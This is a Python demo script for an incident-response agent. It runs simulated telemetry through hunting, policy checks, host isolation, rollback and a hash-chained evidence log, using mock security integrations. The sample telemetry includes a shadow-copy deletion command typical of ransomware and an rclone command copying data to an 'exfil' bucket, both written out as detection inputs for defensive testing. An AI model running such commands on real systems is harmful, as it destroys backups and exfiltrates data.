"""End-to-end demo: simulated telemetry → hunt → policy → containment → rollback.

Run with: ``python -m athena_ir.demo``
"""

from __future__ import annotations

import json

from athena_ir.core.agent import AthenaAgent
from athena_ir.core.policy import PolicyKernel
from athena_ir.core.state import StateStore
from athena_ir.hunting.engine import HuntingEngine
from athena_ir.integrations.base import MockEDR, MockSIEM, MockTicketing
from athena_ir.ir.containment import ContainmentEngine
from athena_ir.ir.evidence import EvidenceChain
from athena_ir.ir.responder import Responder
from athena_ir.verify.monitor import InvariantMonitor

SIMULATED_TELEMETRY = [
    {
        "host_id": "host-finance-01",
        "process": "svchost.exe",
        "command": "vssadmin delete shadows /all /quiet",
        "failed_logins": 10,
        "egress_bytes": 1e9,
        "new_services": 5,
        "tactic": "ransomware",
        "dst": "203.0.113.7",
    },
    {
        "host_id": "host-dev-03",
        "process": "sshd",
        "command": "ssh internal-jump-01",
        "failed_logins": 9,
        "egress_bytes": 0,
        "new_services": 0,
        "tactic": "lateral_movement",
        "dst": "10.0.0.5",
    },
    {
        "host_id": "host-backup-02",
        "process": "rclone",
        "command": "rclone copy /data s3:exfil-bucket --bwlimit 5M",
        "failed_logins": 0,
        "egress_bytes": 2e9,
        "new_services": 5,
        "tactic": "exfiltration",
        "dst": "198.51.100.23",
    },
    {
        "host_id": "host-dns-01",
        "process": "systemd",
        "command": "systemctl restart unbound",
        "failed_logins": 0,
        "egress_bytes": 0,
        "new_services": 0,
        "tactic": "",
        "dst": "",
    },
]


def build_agent() -> tuple[AthenaAgent, MockEDR, EvidenceChain, ContainmentEngine]:
    store = StateStore(blast_radius_limit=3)
    edr = MockEDR()
    siem = MockSIEM()
    ticketing = MockTicketing()
    evidence = EvidenceChain()
    containment = ContainmentEngine(store, edr)
    kernel = PolicyKernel(store)
    hunter = HuntingEngine()
    responder = Responder(store, containment, edr, siem, ticketing, evidence)
    monitor = InvariantMonitor(store, containment, evidence)
    return AthenaAgent(store, kernel, hunter, responder, monitor), edr, evidence, containment


def main() -> None:
    agent, edr, evidence, containment = build_agent()
    print("=== ATHENA-IR demo: ransomware + exfil scenario ===\n")

    trace = agent.run_cycle(SIMULATED_TELEMETRY)
    for event in trace:
        print(json.dumps(event, default=str))

    print("\n=== containment state ===")
    for host in edr.isolated:
        print(f"  isolated: {host}")

    print("\n=== rollback ===")
    for rec in list(containment.history):
        if rec.action_type == "isolate_host" and rec.success:
            containment.rollback(rec)
            print(f"  rolled back isolation of {rec.target}")

    print("\n=== evidence chain ===")
    for cert in evidence.certificates:
        print(f"  {cert.id} {cert.action} {cert.target} hash={cert.hash[:16]}…")
    print(f"  chain integrity: {'OK' if evidence.verify() else 'TAMPERED'}")
    print("\nDemo complete.")


if __name__ == "__main__":
    main()
